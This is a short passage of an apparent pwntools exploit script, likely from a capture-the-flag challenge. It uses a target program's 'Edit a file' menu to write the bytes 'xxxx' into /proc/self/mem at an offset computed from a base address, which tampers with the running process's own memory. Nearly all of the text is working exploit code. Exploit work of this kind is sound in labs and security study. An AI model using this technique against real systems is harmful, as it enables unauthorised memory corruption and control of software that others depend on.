target = base + 0x2014
p.recvuntil(b'\n')
p.recvuntil(b'> ')
p.sendline(b'2')                # Edit a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
# -> Wrote 4 bytes.
